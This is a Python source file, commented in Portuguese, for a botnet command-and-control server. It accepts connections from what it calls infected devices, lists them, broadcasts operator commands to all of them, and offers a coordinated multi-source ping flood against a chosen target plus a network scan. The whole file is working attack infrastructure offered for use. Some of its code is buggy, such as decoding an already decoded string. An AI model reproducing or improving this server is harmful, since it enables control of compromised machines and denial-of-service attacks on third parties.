# Envia os comandos aos dispositivos infectados
#manter o código com comentários

import socket
import threading
from icmplib import ping
from agent import scanNetwork
from concurrent.futures import ThreadPoolExecutor

#lista de conexões e endereços
conexoes = []
enderecos = []

# Função para aceitar conexões dos dispositivos infectados
def handleClient(conn, addr):
    print(f"Conexão recebida de {addr[0]}:{addr[1]}")
    conexoes.append(conn)
    enderecos.append(addr)

    try:
        while True:
            data = conn.recv(1024).decode()
            if not data:
                break
            print(f"Recebido de {addr[0]}:{addr[1]}: {data.decode()}")
    except:
        print(f"Erro na conexão com {addr[0]}:{addr[1]}")
    finally:
        conn.close()
        conexoes.remove(conn)
        enderecos.remove(addr)
        print(f"Conexão encerrada de {addr[0]}:{addr[1]}")

def aceitarConexoes(server):
    while True:
        conn, addr = server.accept()
        threading.Thread(target=handleClient, args=(conn, addr)).start()

# Função para estabelecer a conexão e enviar comandos aos dispositivos infectados
def main():
    host = '0.0.0.0'
    port = 44444
    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.bind((host, port))
    server.listen(9)

    print(f"Servidor de comando e controle iniciado em {host}:{port}")

    #Thread para aceitar conexões
    threading.Thread(target=aceitarConexoes, args=(server,)).start()

    while True:
        comando = input("comando: ")
        if comando.lower() == "sair":
            break
        if comando.lower() == "listar":
            print("Dispositivos conectados:")
            for i, addr in enumerate(enderecos):
                print(f"{i+1}. {addr[0]}:{addr[1]}")
        if comando.lower() == "limpar":
            conexoes.clear()
            enderecos.clear()
            print("Lista de dispositivos conectados limpa.")
        if comando.split()[0].lower() == "ping":
            alvo = comando.split()[1]
            count = int(comando.split()[3])
            interval = int(comando.split()[5])
            timeout = int(comando.split()[7])
            pingDevice(comando, alvo, count, interval, timeout)
        if comando.lower() == "help":
            print("Comandos disponíveis:")
            print("listar - Lista os dispositivos conectados")
            print("limpar - Limpa a lista de dispositivos conectados")
            print("ping -a <alvo> -c <count> -i <interval> -t <timeout> -s <source>")
            print("sair - Encerra o servidor de comando e controle")
            print("scan <alvo> - Realiza varredura na rede do alvo (xxx.xxx.xxx)")
        if comando.split()[0].lower() == "scan":
            alvo = comando.split()[1]
            scanNetwork(alvo)

        for conn in conexoes:
            try:
                conn.send(comando.encode())
            except:
                print(f"Erro ao enviar comando para {enderecos[conexoes.index(conn)][0]}:{enderecos[conexoes.index(conn)][1]}")

def pingDevice(comando, alvo, count, interval, timeout):
    if comando.split()[9] == "/all":        
        # Envia pings para o alvo usando múltiplos endereços de origem
        with ThreadPoolExecutor() as executor:
            futures = []
            for addr in enderecos:
                future = executor.submit(ping, alvo, count=count, interval=interval, source=addr[0], timeout=timeout)
                futures.append(future)
    
            for future in futures:
                try:
                    resposta = future.result()
                    print(f"Ping para {alvo}: {resposta.packets_received}/{resposta.packets_sent} pacotes recebidos, tempo médio de resposta: {resposta.avg_rtt} ms")
                except:
                    print(f"Erro ao enviar ping para {alvo}")
                    break
    else:
                    # Envia pings para o alvo usando o primeiro endereço de origem
                    try:
                        resposta = ping(alvo, count=count, interval=interval, source=comando.split()[8], timeout=timeout)
                        print(f"Ping para {alvo}: {resposta.packets_received}/{resposta.packets_sent} pacotes recebidos, tempo médio de resposta: {resposta.avg_rtt} ms")
                    except:
                        print(f"Erro ao enviar ping para {alvo}")

if __name__ == "__main__":
    main()